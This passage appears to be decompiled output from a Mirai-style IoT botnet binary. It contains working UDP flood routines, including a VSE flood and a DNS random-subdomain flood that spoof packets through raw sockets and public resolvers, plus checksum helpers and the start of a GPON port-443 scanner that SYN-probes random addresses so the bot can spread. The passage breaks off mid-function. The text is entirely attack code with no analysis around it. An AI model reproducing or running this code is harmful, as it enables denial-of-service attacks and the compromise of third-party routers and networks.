  uVar6 = attack_get_opt_int(param_3,param_4,0,0x200);
  uVar7 = attack_get_opt_int(param_3,param_4,0x1a,1);
  uVar8 = attack_get_opt_int(param_3,param_4,0x1b,1);
  cVar1 = attack_get_opt_int(param_3,param_4,1,1);
  local_38.sa_family = 0;
  local_38.sa_data[0] = '\0';
  local_38.sa_data[1] = '\0';
  local_38.sa_data[2] = '\0';
  local_38.sa_data[3] = '\0';
  local_38.sa_data[4] = '\0';
  local_38.sa_data[5] = '\0';
  local_38.sa_data[6] = '\0';
  local_38.sa_data[7] = '\0';
  local_38.sa_data[8] = '\0';
  local_38.sa_data[9] = '\0';
  local_38.sa_data[10] = '\0';
  local_38.sa_data[0xb] = '\0';
  local_38.sa_data[0xc] = '\0';
  local_38.sa_data[0xd] = '\0';
  __buf = (void *)attack_get_opt_str(param_3,param_4,0x1c,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0x1d,0);
  uVar9 = uVar9 & 0xff;
  if ((uVar5 & 0xffff) == 0xffff) {
    uVar5 = rand_next();
    iVar14 = (int)((ulonglong)uVar5 * (ulonglong)DAT_0000ebd8 >> 0x20);
    iVar14 = (uVar5 + (iVar14 + (uVar5 - iVar14 >> 1) >> 0xf) * -0xd8ef + 10000) * 0x10000;
    local_44 = (ushort)((uint)iVar14 >> 8) | (ushort)(byte)((uint)iVar14 >> 0x18);
  }
  else {
    local_44 = (ushort)(byte)(uVar5 >> 8) | (ushort)((uVar5 & 0xff) << 8);
  }
  if (__buf == (void *)0x0) {
    uVar7 = uVar7 & 0xffff;
    if (uVar7 == 1 && (uVar8 & 0xffff) == 1) {
      uVar6 = uVar6 & 0xffff;
    }
    else {
      uVar11 = rand_next();
      __aeabi_uidivmod(uVar11,(uVar8 & 0xffff) - uVar7);
      uVar6 = uVar7 + extraout_r1 & 0xffff;
    }
  }
  else {
    uVar6 = util_strlen(__buf);
    uVar6 = uVar6 & 0xffff;
  }
  if (param_1 != 0) {
    sVar13 = 0;
    iVar14 = 0;
    local_3c = 0;
    do {
      pvVar10 = calloc(0xffff,1);
      *(void **)(local_3c + (int)pvVar3) = pvVar10;
      if (uVar2 == 0xffff) {
        uVar7 = rand_next();
        iVar12 = (int)((ulonglong)uVar7 * (ulonglong)DAT_0000ebd8 >> 0x20);
        iVar12 = (uVar7 + (iVar12 + (uVar7 - iVar12 >> 1) >> 0xf) * -0xd8ef + 10000) * 0x10000;
        *(ushort *)(param_2 + iVar14 + 2) =
             (ushort)((uint)iVar12 >> 8) | (ushort)(byte)((uint)iVar12 >> 0x18);
      }
      else {
        *(ushort *)(param_2 + iVar14 + 2) = uVar2 >> 8 | uVar2 << 8;
      }
      __addr = (sockaddr *)(param_2 + iVar14);
      iVar12 = socket(2,2,0x11);
      sVar13 = sVar13 + 1;
      iVar14 = iVar14 + 0x18;
      *(int *)(local_3c + (int)pvVar4) = iVar12;
      if (iVar12 == -1) {
        return;
      }
      local_38.sa_data[2] = '\0';
      local_38.sa_data[3] = '\0';
      local_38.sa_data[4] = '\0';
      local_38.sa_data[5] = '\0';
      local_38.sa_data._0_2_ = local_44;
      local_38.sa_family = 2;
      bind(iVar12,&local_38,0x10);
      if ((byte)__addr[1].sa_data[2] < 0x20) {
        uVar5._0_2_ = __addr[1].sa_family;
        uVar5._2_1_ = __addr[1].sa_data[0];
        uVar5._3_1_ = __addr[1].sa_data[1];
        uVar7 = rand_next();
        uVar7 = (uVar5 >> 0x18 | (uVar5 & 0xff0000) >> 8 | (uVar5 & 0xff00) << 8 | uVar5 << 0x18) +
                (uVar7 >> __addr[1].sa_data[2]);
        *(uint *)(__addr->sa_data + 2) =
             uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 | uVar7 * 0x1000000;
      }
      connect(*(int *)(local_3c + (int)pvVar4),__addr,0x10);
      local_3c = local_3c + 4;
    } while (sVar13 != param_1);
  }
  do {
    iVar14 = 0;
    while (iVar14 < (int)param_1) {
      iVar12 = iVar14 * 4;
      pvVar10 = *(void **)((int)pvVar3 + iVar14 * 4);
      if (__buf == (void *)0x0) {
        if (cVar1 == '\0') {
          if (uVar9 == 0) goto LAB_0000ea94;
LAB_0000eafc:
          uVar7 = 0;
          do {
            uVar7 = uVar7 + 1;
            send(*(int *)(iVar12 + (int)pvVar4),pvVar10,uVar6,0x4000);
          } while (uVar9 != uVar7);
          iVar14 = iVar14 + 1;
        }
        else {
          rand_str(pvVar10,uVar6);
          if (uVar9 != 0) goto LAB_0000eafc;
LAB_0000ea94:
          send(*(int *)(iVar12 + (int)pvVar4),pvVar10,uVar6,0x4000);
          iVar14 = iVar14 + 1;
        }
      }
      else {
        uVar6 = util_strlen(__buf);
        uVar6 = uVar6 & 0xffff;
        if (uVar9 == 0) {
          send(*(int *)((int)pvVar4 + iVar14 * 4),__buf,uVar6,0x4000);
          iVar14 = iVar14 + 1;
        }
        else {
          uVar7 = 0;
          do {
            uVar7 = uVar7 + 1;
            send(*(int *)((int)pvVar4 + iVar12),__buf,uVar6,0x4000);
          } while (uVar7 != uVar9);
          iVar14 = iVar14 + 1;
        }
      }
    }
  } while( true );
}

// ---- attack_udp_vse @ 0000ebdc ----

void attack_udp_vse(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 *puVar1;
  byte bVar2;
  byte bVar3;
  char cVar4;
  undefined2 uVar5;
  void *pvVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  undefined4 uVar11;
  int __fd;
  int iVar12;
  void *pvVar13;
  uint uVar14;
  uint uVar15;
  sockaddr *__addr;
  byte *pbVar16;
  uint local_30;
  int local_2c [2];
  
  pvVar6 = calloc(param_1,4);
  bVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar7 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,0);
  uVar8 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar9 = attack_get_opt_int(param_3,param_4,7,0x6987);
  uVar10 = attack_get_opt_int(param_3,param_4,0x1d,0);
  table_unlock_val(0x4b);
  uVar11 = table_retrieve_val(0x4b,&local_30);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar12 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar12 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          iVar12 = local_2c[0];
          pvVar13 = calloc(0x80,1);
          *(void **)((int)pvVar6 + iVar12 * 4) = pvVar13;
          pbVar16 = *(byte **)((int)pvVar6 + local_2c[0] * 4);
          *pbVar16 = *pbVar16 & 0x4f | 0x40;
          *pbVar16 = *pbVar16 & 0xf5 | 5;
          pbVar16[1] = bVar2;
          iVar12 = local_30 * 0x10000 + 0x200000;
          *(ushort *)(pbVar16 + 2) =
               (ushort)((uint)iVar12 >> 8) | (ushort)(byte)((uint)iVar12 >> 0x18);
          iVar12 = ((local_30 & 0xffff) + 0xc) * 0x10000;
          pbVar16[8] = bVar3;
          pbVar16[9] = 0x11;
          puVar1 = DAT_0000f098;
          if (cVar4 != '\0') {
            pbVar16[6] = 0x40;
            pbVar16[7] = 0;
          }
          *(undefined4 *)(pbVar16 + 0xc) = *puVar1;
          *(undefined4 *)(pbVar16 + 0x10) = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar16 + 4) =
               (ushort)(((uVar7 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar7 >> 8);
          *(ushort *)(pbVar16 + 0x16) =
               (ushort)(((uVar9 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar9 >> 8);
          pbVar16[0x1c] = 0xff;
          pbVar16[0x1d] = 0xff;
          pbVar16[0x1e] = 0xff;
          pbVar16[0x1f] = 0xff;
          *(ushort *)(pbVar16 + 0x18) =
               (ushort)((uint)iVar12 >> 8) | (ushort)(byte)((uint)iVar12 >> 0x18);
          *(ushort *)(pbVar16 + 0x14) =
               (ushort)(((uVar8 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar8 >> 8);
          util_memcpy(pbVar16 + 0x20,uVar11,local_30);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar12 = local_2c[0] * 0x18 + param_2;
            pvVar13 = *(void **)((int)pvVar6 + local_2c[0] * 4);
            if (*(byte *)(iVar12 + 0x14) < 0x20) {
              uVar14 = *(uint *)(iVar12 + 0x10);
              uVar15 = rand_next();
              uVar15 = (uVar14 >> 0x18 | (uVar14 & 0xff0000) >> 8 | (uVar14 & 0xff00) << 8 |
                       uVar14 << 0x18) + (uVar15 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)((int)pvVar13 + 0x10) =
                   uVar15 >> 0x18 | (uVar15 & 0xff0000) >> 8 | (uVar15 & 0xff00) << 8 |
                   uVar15 * 0x1000000;
            }
            if ((uVar7 & 0xffff) == 0xffff) {
              uVar5 = rand_next();
              *(undefined2 *)((int)pvVar13 + 4) = uVar5;
            }
            if ((uVar8 & 0xffff) == 0xffff) {
              uVar5 = rand_next();
              *(undefined2 *)((int)pvVar13 + 0x14) = uVar5;
            }
            if ((uVar9 & 0xffff) == 0xffff) {
              uVar5 = rand_next();
              *(undefined2 *)((int)pvVar13 + 0x16) = uVar5;
            }
            *(undefined2 *)((int)pvVar13 + 10) = 0;
            uVar5 = checksum_generic(pvVar13,0x14);
            *(undefined2 *)((int)pvVar13 + 10) = uVar5;
            *(undefined2 *)((int)pvVar13 + 0x1a) = 0;
            uVar5 = checksum_tcpudp(pvVar13,(int)pvVar13 + 0x14,*(undefined2 *)((int)pvVar13 + 0x18)
                                    ,local_30 + 0xc);
            *(undefined2 *)((int)pvVar13 + 0x1a) = uVar5;
            __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar13 + 0x16);
            if ((uVar10 & 0xff) == 0) {
              sendto(__fd,pvVar13,local_30 + 0x20,0x4000,__addr,0x10);
            }
            else {
              uVar15 = 0;
              do {
                uVar15 = uVar15 + 1;
                sendto(__fd,pvVar13,local_30 + 0x20,0x4000,
                       (sockaddr *)(local_2c[0] * 0x18 + param_2),0x10);
              } while (uVar15 != (uVar10 & 0xff));
            }
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_dns @ 0000f09c ----

void attack_udp_dns(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  byte bVar3;
  char cVar4;
  undefined2 uVar5;
  void *pvVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  int iVar14;
  uint uVar15;
  char *__file;
  int iVar16;
  ssize_t sVar17;
  undefined4 uVar18;
  int iVar19;
  int iVar20;
  void *pvVar21;
  int iVar22;
  int extraout_r1;
  byte *pbVar23;
  uint uVar24;
  byte *pbVar25;
  byte *pbVar26;
  int iVar27;
  byte bVar28;
  sockaddr *__addr;
  bool bVar29;
  bool bVar30;
  in_addr_t local_88c;
  uint local_86c;
  byte abStack_84c [2048];
  char local_4c [32];
  int local_2c [2];
  
  pvVar6 = calloc(param_1,4);
  bVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar7 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,0);
  uVar8 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar9 = attack_get_opt_int(param_3,param_4,7,0x35);
  uVar10 = attack_get_opt_int(param_3,param_4,9,0xffff);
  uVar11 = attack_get_opt_int(param_3,param_4,0,0xc);
  uVar12 = attack_get_opt_int(param_3,param_4,0x1a,1);
  uVar13 = attack_get_opt_int(param_3,param_4,0x1b,1);
  iVar14 = attack_get_opt_str(param_3,param_4,8,0);
  uVar15 = attack_get_opt_int(param_3,param_4,0x1d,0);
  table_unlock_val(0x4c);
  __file = (char *)table_retrieve_val(0x4c,0);
  iVar16 = open(__file,0);
  table_lock_val(0x4c);
  if (-1 < iVar16) {
    sVar17 = read(iVar16,abStack_84c,0x800);
    close(iVar16);
    table_unlock_val(0x4d);
    uVar18 = table_retrieve_val(0x4d,0);
    iVar16 = util_stristr(abStack_84c,sVar17,uVar18);
    table_lock_val(0x4d);
    if ((iVar16 != -1) && (iVar16 < sVar17)) {
      pbVar23 = abStack_84c + iVar16;
      bVar29 = false;
      iVar19 = iVar16;
      do {
        uVar24 = (uint)*pbVar23;
        pbVar23 = pbVar23 + 1;
        if (bVar29) {
LAB_0000f2f0:
          bVar30 = 0x2d < uVar24;
          if (uVar24 != 0x2e) {
            bVar30 = 8 < uVar24 - 0x30;
          }
          if ((bVar30 && (uVar24 != 0x2e && uVar24 - 0x30 != 9)) || (sVar17 + -1 == iVar19)) {
            util_memcpy(local_4c,abStack_84c + iVar16,iVar19 - iVar16);
            local_4c[iVar19 - iVar16] = '\0';
            local_88c = inet_addr(local_4c);
            goto switchD_0000f75c_default;
          }
        }
        else if (uVar24 != 9 && uVar24 != 0x20) {
          bVar29 = true;
          goto LAB_0000f2f0;
        }
        iVar19 = iVar19 + 1;
      } while (iVar19 != sVar17);
    }
  }
  uVar24 = rand_next();
  switch(uVar24 & 3) {
  case 0:
    local_88c = 0x8080808;
    break;
  case 1:
    local_88c = DAT_0000f838;
    break;
  case 2:
    local_88c = 0x6400640;
    break;
  case 3:
    local_88c = 0x2020204;
  }
switchD_0000f75c_default:
  if (iVar14 != 0) {
    uVar12 = uVar12 & 0xffff;
    iVar16 = util_strlen(iVar14);
    if (uVar12 != 1 || (uVar13 & 0xffff) != 1) {
      uVar18 = rand_next();
      __aeabi_uidivmod(uVar18,(uVar13 & 0xffff) - uVar12);
      uVar11 = extraout_r1 + uVar12;
    }
    local_86c = uVar11 & 0xff;
    iVar19 = socket(2,3,0x11);
    if (iVar19 != -1) {
      local_2c[0] = 1;
      iVar20 = setsockopt(iVar19,0,3,local_2c,4);
      if (iVar20 != -1) {
        uVar12 = uVar10 & 0xffff;
        uVar13 = uVar12;
        if (param_1 == 0) {
          uVar13 = local_86c;
        }
        local_2c[0] = 0;
        if (param_1 == 0) {
          iVar16 = uVar13 + iVar16;
        }
        else {
          iVar20 = (iVar16 + local_86c) * 0x10000;
          iVar27 = iVar20 + 0x1b0000;
          iVar20 = iVar20 + 0x2f0000;
          do {
            iVar22 = local_2c[0];
            pvVar21 = calloc(600,1);
            *(void **)((int)pvVar6 + iVar22 * 4) = pvVar21;
            pbVar23 = *(byte **)((int)pvVar6 + local_2c[0] * 4);
            *pbVar23 = *pbVar23 & 0x4f | 0x40;
            *pbVar23 = *pbVar23 & 0xf5 | 5;
            pbVar23[1] = bVar2;
            if (cVar4 != '\0') {
              pbVar23[6] = 0x40;
              pbVar23[7] = 0;
            }
            pbVar23[8] = bVar3;
            pbVar23[9] = 0x11;
            pbVar26 = pbVar23 + local_86c + 0x29;
            *(undefined4 *)(pbVar23 + 0xc) = *DAT_0000f834;
            *(ushort *)(pbVar23 + 2) =
                 (ushort)((uint)(iVar20 * 0x100) >> 0x10) | (ushort)(byte)((uint)iVar20 >> 0x18);
            *(ushort *)(pbVar23 + 4) =
                 (ushort)(((uVar7 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar7 >> 8);
            *(ushort *)(pbVar23 + 0x18) =
                 (ushort)((uint)(iVar27 * 0x100) >> 0x10) | (ushort)(byte)((uint)iVar27 >> 0x18);
            *(ushort *)(pbVar23 + 0x16) =
                 (ushort)(((uVar9 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar9 >> 8);
            *(ushort *)(pbVar23 + 0x14) =
                 (ushort)(((uVar8 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar8 >> 8);
            pbVar23[0x20] = 0;
            pbVar23[0x21] = 1;
            pbVar23[0x1e] = 1;
            pbVar23[0x1f] = 0;
            pbVar23[0x28] = (byte)uVar11;
            *(in_addr_t *)(pbVar23 + 0x10) = local_88c;
            *(ushort *)(pbVar23 + 0x1c) =
                 (ushort)((uVar12 << 0x18) >> 0x10) | (ushort)(byte)(uVar10 >> 8);
            util_memcpy(pbVar26 + 1,iVar14,iVar16 + 1);
            pbVar23 = pbVar26;
            if (iVar16 < 1) {
              bVar28 = 0;
            }
            else {
              bVar28 = 0;
              iVar22 = 0;
              do {
                pbVar25 = (byte *)(uint)*(byte *)(iVar22 + iVar14);
                bVar29 = pbVar25 == (byte *)0x2e;
                if (bVar29) {
                  pbVar25 = pbVar26 + iVar22;
                }
                iVar22 = iVar22 + 1;
                bVar1 = bVar28 + 1;
                if (bVar29) {
                  *pbVar23 = bVar28;
                  pbVar23 = pbVar25 + 1;
                  bVar1 = 0;
                }
                bVar28 = bVar1;
              } while (iVar22 != iVar16);
            }
            *pbVar23 = bVar28;
            local_2c[0] = local_2c[0] + 1;
            (pbVar26 + iVar16 + 4)[0] = 0;
            (pbVar26 + iVar16 + 4)[1] = 1;
            (pbVar26 + iVar16 + 2)[0] = 0;
            (pbVar26 + iVar16 + 2)[1] = 1;
          } while (local_2c[0] < (int)param_1);
          iVar16 = local_86c + iVar16;
        }
        do {
          do {
          } while (param_1 == 0);
          do {
            local_2c[0] = 0;
            do {
              pvVar21 = *(void **)((int)pvVar6 + local_2c[0] * 4);
              if ((uVar7 & 0xffff) == 0xffff) {
                uVar5 = rand_next();
                *(undefined2 *)((int)pvVar21 + 4) = uVar5;
              }
              if ((uVar8 & 0xffff) == 0xffff) {
                uVar5 = rand_next();
                *(undefined2 *)((int)pvVar21 + 0x14) = uVar5;
              }
              if ((uVar9 & 0xffff) == 0xffff) {
                uVar5 = rand_next();
                *(undefined2 *)((int)pvVar21 + 0x16) = uVar5;
              }
              if (uVar12 == 0xffff) {
                uVar5 = rand_next();
                *(undefined2 *)((int)pvVar21 + 0x1c) = uVar5;
              }
              rand_alphastr((int)pvVar21 + 0x29,local_86c);
              *(undefined2 *)((int)pvVar21 + 10) = 0;
              uVar5 = checksum_generic(pvVar21,0x14);
              *(undefined2 *)((int)pvVar21 + 10) = uVar5;
              *(undefined2 *)((int)pvVar21 + 0x1a) = 0;
              uVar5 = checksum_tcpudp(pvVar21,(int)pvVar21 + 0x14,
                                      *(undefined2 *)((int)pvVar21 + 0x18),iVar16 + 0x1b);
              __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
              *(undefined2 *)((int)pvVar21 + 0x1a) = uVar5;
              *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar21 + 0x16);
              *(in_addr_t *)(__addr->sa_data + 2) = local_88c;
              if ((uVar15 & 0xff) == 0) {
                sendto(iVar19,pvVar21,iVar16 + 0x2fU,0x4000,__addr,0x10);
              }
              else {
                uVar11 = 0;
                do {
                  sendto(iVar19,pvVar21,iVar16 + 0x2fU,0x4000,
                         (sockaddr *)(local_2c[0] * 0x18 + param_2),0x10);
                  uVar11 = uVar11 + 1;
                } while (uVar11 != (uVar15 & 0xff));
              }
              local_2c[0] = local_2c[0] + 1;
            } while (local_2c[0] < (int)param_1);
          } while (param_1 != 0);
        } while( true );
      }
      close(iVar19);
    }
  }
  return;
}

// ---- checksum_generic @ 0000f83c ----

uint checksum_generic(ushort *param_1,uint param_2)

{
  ushort *puVar1;
  uint uVar2;
  
  if (param_2 < 2) {
    uVar2 = 0;
  }
  else {
    uVar2 = 0;
    puVar1 = param_1;
    do {
      param_2 = param_2 - 2;
      param_1 = puVar1 + 1;
      uVar2 = uVar2 + *puVar1;
      puVar1 = param_1;
    } while (1 < param_2);
  }
  if (param_2 == 1) {
    uVar2 = uVar2 + (byte)*param_1;
  }
  uVar2 = (uVar2 & 0xffff) + (uVar2 >> 0x10);
  return ~(uVar2 + (uVar2 >> 0x10)) & 0xffff;
}

// ---- checksum_tcpudp @ 0000f88c ----

uint checksum_tcpudp(int param_1,ushort *param_2,int param_3,int param_4)

{
  uint uVar1;
  ushort *puVar2;
  int iVar3;
  
  if (param_4 < 2) {
    iVar3 = 0;
  }
  else {
    iVar3 = 0;
    puVar2 = param_2;
    do {
      param_4 = param_4 + -2;
      param_2 = puVar2 + 1;
      iVar3 = iVar3 + (uint)*puVar2;
      puVar2 = param_2;
    } while (1 < param_4);
  }
  if (param_4 == 1) {
    iVar3 = iVar3 + (uint)(byte)*param_2;
  }
  for (uVar1 = (*(uint *)(param_1 + 0x10) & 0xffff) + (*(uint *)(param_1 + 0xc) & 0xffff) +
               (*(uint *)(param_1 + 0xc) >> 0x10) + (*(uint *)(param_1 + 0x10) >> 0x10) + param_3 +
               iVar3 + (uint)*(byte *)(param_1 + 9) * 0x100; uVar1 >> 0x10 != 0;
      uVar1 = (uVar1 & 0xffff) + (uVar1 >> 0x10)) {
  }
  return ~uVar1 & 0xffff;
}

// ---- gpon443_kill @ 0000f930 ----

void gpon443_kill(void)

{
  kill(*DAT_0000f954,9);
  return;
}

// ---- gpon443_setup_connection @ 0000f958 ----

void gpon443_setup_connection(int *param_1)

{
  int iVar1;
  uint uVar2;
  sockaddr local_20;
  
  local_20.sa_family = 0;
  local_20.sa_data[0] = '\0';
  local_20.sa_data[1] = '\0';
  local_20.sa_data[2] = '\0';
  local_20.sa_data[3] = '\0';
  local_20.sa_data[4] = '\0';
  local_20.sa_data[5] = '\0';
  local_20.sa_data[6] = '\0';
  local_20.sa_data[7] = '\0';
  local_20.sa_data[8] = '\0';
  local_20.sa_data[9] = '\0';
  local_20.sa_data[10] = '\0';
  local_20.sa_data[0xb] = '\0';
  local_20.sa_data[0xc] = '\0';
  local_20.sa_data[0xd] = '\0';
  if (*param_1 != -1) {
    close(*param_1);
  }
  iVar1 = socket(2,1,0);
  *param_1 = iVar1;
  if (iVar1 != -1) {
    param_1[5] = 0;
    util_zero(param_1 + 6,0x438);
    iVar1 = *param_1;
    uVar2 = fcntl(iVar1,3,0);
    fcntl(iVar1,4,uVar2 | 0x800);
    local_20.sa_data._2_4_ = param_1[3];
    uVar2 = (uint)*(ushort *)(param_1 + 4);
    local_20.sa_data._0_2_ = *(ushort *)(param_1 + 4);
    local_20.sa_family = 2;
    if (1 < param_1[2] - 3U) {
      uVar2 = 1;
    }
    param_1[1] = *DAT_0000fa2c;
    if (1 < param_1[2] - 3U) {
      param_1[2] = uVar2;
    }
    connect(*param_1,&local_20,0x10);
  }
  return;
}

// ---- gpon443_scanner @ 0000fa30 ----

void gpon443_scanner(void)

{
  byte bVar1;
  char cVar2;
  byte *pbVar3;
  byte *pbVar4;
  undefined2 uVar5;
  undefined2 uVar6;
  __pid_t _Var7;
  int iVar8;
  time_t tVar9;
  void *pvVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  int *piVar14;
  ssize_t sVar15;
  char *pcVar16;
  size_t sVar17;
  int iVar18;
  int iVar19;
  int *piVar20;
  int *piVar21;
  uint uVar22;
  int iVar23;
  undefined4 uVar24;
  bool bVar25;
  bool bVar26;
  int local_73c;
  undefined1 auStack_736 [9];
  char local_72d;
  uint local_72a;
  int local_726;
  short local_722;
  ushort local_720;
  uint local_71a;
  byte local_715;
  fd_set local_14c;
  fd_set local_cc;
  sockaddr local_4c;
  timeval local_3c;
  socklen_t local_34;
  int local_30;
  int local_2c [2];
  
  local_2c[0] = 0;
  _Var7 = fork();
  *DAT_000105c0 = _Var7;
  if (0 < _Var7 || _Var7 == -1) {
    return;
  }
  iVar8 = util_local_addr();
  *DAT_000105c4 = iVar8;
  rand_init();
  tVar9 = time((time_t *)0x0);
  *DAT_000105c8 = tVar9;
  pvVar10 = calloc(0x100,0x2b68);
  *DAT_000105cc = (int)pvVar10;
  iVar8 = 0;
  do {
    iVar23 = *DAT_000105cc;
    local_2c[0] = iVar8 + 1;
    *(undefined4 *)(iVar8 * 0x2b68 + iVar23) = 0xffffffff;
    *(undefined4 *)(iVar8 * 0x2b68 + iVar23 + 0x2b64) = 0;
    *(undefined4 *)(iVar8 * 0x2b68 + iVar23 + 8) = 0;
    iVar8 = local_2c[0];
  } while (local_2c[0] < 0x100);
  iVar8 = socket(2,3,6);
  *DAT_000105d0 = iVar8;
  if (iVar8 != -1) {
    uVar11 = fcntl(iVar8,3,0);
    fcntl(iVar8,4,uVar11 | 0x800);
    local_2c[0] = 1;
    iVar8 = setsockopt(*DAT_000105d0,0,3,local_2c,4);
    if (iVar8 == 0) {
      do {
        uVar11 = rand_next();
        pbVar3 = DAT_000105d4;
      } while (((uVar11 & 0xff) << 8 | (uVar11 << 0x10) >> 0x18) < 0x400);
      *DAT_000105d4 = *DAT_000105d4 & 0xf5 | 5;
      *pbVar3 = *pbVar3 & 0x4f | 0x40;
      pbVar3[2] = 0;
      pbVar3[3] = 0x28;
      uVar5 = rand_next();
      iVar8 = DAT_000105d8;
      bVar1 = *(byte *)(DAT_000105d8 + 0xc);
      pbVar3[8] = 0x40;
      *(undefined2 *)(pbVar3 + 4) = uVar5;
      pbVar3[9] = 6;
      *(byte *)(iVar8 + 0xc) = bVar1 & 0x5f | 0x50;
      *(undefined2 *)(iVar8 + 2) = 0xbb01;
      *(short *)(pbVar3 + 0x14) = (short)uVar11;
      uVar5 = rand_next();
      *(byte *)(iVar8 + 0xd) = *(byte *)(iVar8 + 0xd) | 2;
      *(undefined2 *)(iVar8 + 0xe) = uVar5;
      do {
        iVar8 = *DAT_000105c8;
        if (local_73c != iVar8) {
          local_2c[0] = 0;
          do {
            local_4c.sa_data[10] = '\0';
            local_4c.sa_data[0xb] = '\0';
            local_4c.sa_data[0xc] = '\0';
            local_4c.sa_data[0xd] = '\0';
            local_4c.sa_family = 0;
            local_4c.sa_data[0] = '\0';
            local_4c.sa_data[1] = '\0';
            local_4c.sa_data[2] = '\0';
            local_4c.sa_data[3] = '\0';
            local_4c.sa_data[4] = '\0';
            local_4c.sa_data[5] = '\0';
            local_4c.sa_data[6] = '\0';
            local_4c.sa_data[7] = '\0';
            local_4c.sa_data[8] = '\0';
            local_4c.sa_data[9] = '\0';
            uVar5 = rand_next();
            iVar23 = *DAT_000105c4;
            *(undefined2 *)(pbVar3 + 4) = uVar5;
            *(int *)(pbVar3 + 0xc) = iVar23;
            do {
              uVar12 = rand();
              uVar13 = rand_next();
              pbVar4 = DAT_000105d4;
              iVar23 = uVar12 + (uint)((ulonglong)uVar12 * (ulonglong)DAT_000105dc >> 0x23) * -0xf;
              uVar12 = (uint)*(byte *)(DAT_000105e0 + iVar23 * 4);
              bVar25 = uVar12 == 0;
              bVar26 = uVar12 == 0x7f;
              if (!bVar25 && !bVar26) {
                iVar23 = 0;
              }
              uVar5 = (undefined2)iVar23;
              if (bVar25 || bVar26) {
                uVar5 = 1;
              }
            } while (bVar25 || bVar26);
            *(uint *)(pbVar3 + 0x10) =
                 uVar12 | ((uVar13 >> 8 & 0xff) << 0x10) >> 8 | (uVar13 >> 0x10 & 0xff) << 0x10 |
                 uVar13 & 0xff000000;
            *(undefined2 *)(pbVar3 + 10) = uVar5;
            uVar6 = checksum_generic(pbVar4,0x14);
            iVar23 = DAT_000105d8;
            *(undefined2 *)(pbVar3 + 10) = uVar6;
            pbVar4 = DAT_000105d4;
            uVar24 = *(undefined4 *)(pbVar3 + 0x10);
            *(undefined2 *)(iVar23 + 2) = 0xbb01;
            *(undefined4 *)(iVar23 + 4) = uVar24;
            *(undefined2 *)(iVar23 + 0x10) = uVar5;
            uVar5 = checksum_tcpudp(pbVar4,pbVar4 + 0x14,0x1400,0x14);
            piVar14 = DAT_000105d0;
            local_4c.sa_data._2_4_ = *(undefined4 *)(pbVar3 + 0x10);
            *(undefined2 *)(iVar23 + 0x10) = uVar5;
            local_4c.sa_data._0_2_ = *(undefined2 *)(DAT_000105d8 + 2);
            local_4c.sa_family = 2;
            sendto(*piVar14,DAT_000105d4,0x28,0x4000,&local_4c,0x10);
            local_2c[0] = local_2c[0] + 1;
            local_73c = iVar8;
          } while (local_2c[0] < 0x314);
        }
        piVar14 = __GI___errno_location();
        iVar8 = 0;
        while( true ) {
          do {
            *piVar14 = 0;
            uVar12 = recvfrom(*DAT_000105d0,auStack_736,0x5ea,0x4000,(sockaddr *)0x0,
                              (socklen_t *)0x0);
            if (((int)uVar12 < 1) || (*piVar14 == 0xb)) goto LAB_0000ffa4;
          } while ((((uVar12 < 0x28) ||
                    ((((local_726 != *DAT_000105c4 || (local_72d != '\x06')) ||
                      (local_722 != -0x44ff)) ||
                     (((uint)local_720 != (uVar11 & 0xffff) || ((local_715 & 2) == 0)))))) ||
                   ((local_715 & 0x10) == 0)) ||
                  ((((local_715 & 4) != 0 || ((local_715 & 1) != 0)) ||
                   (uVar12 = (local_71a >> 0x18 | (local_71a & 0xff0000) >> 8 |
                              (local_71a & 0xff00) << 8 | local_71a << 0x18) - 1,
                   (uVar12 >> 0x18 | (uVar12 & 0xff0000) >> 8 | (uVar12 & 0xff00) << 8 |
                   uVar12 * 0x1000000) != local_72a))));
          if (0xff < iVar8) break;
          iVar23 = iVar8 * 0x2b68 + *DAT_000105cc;
          if (*(int *)(iVar23 + 8) != 0) {
            iVar18 = (iVar8 + 1) * 0x2b68 + *DAT_000105cc;
            do {
              iVar23 = iVar18;
              iVar8 = iVar8 + 1;
              if (iVar8 == 0x100) goto LAB_0000ffa4;
              iVar18 = iVar23 + 0x2b68;
            } while (*(int *)(iVar23 + 8) != 0);
          }
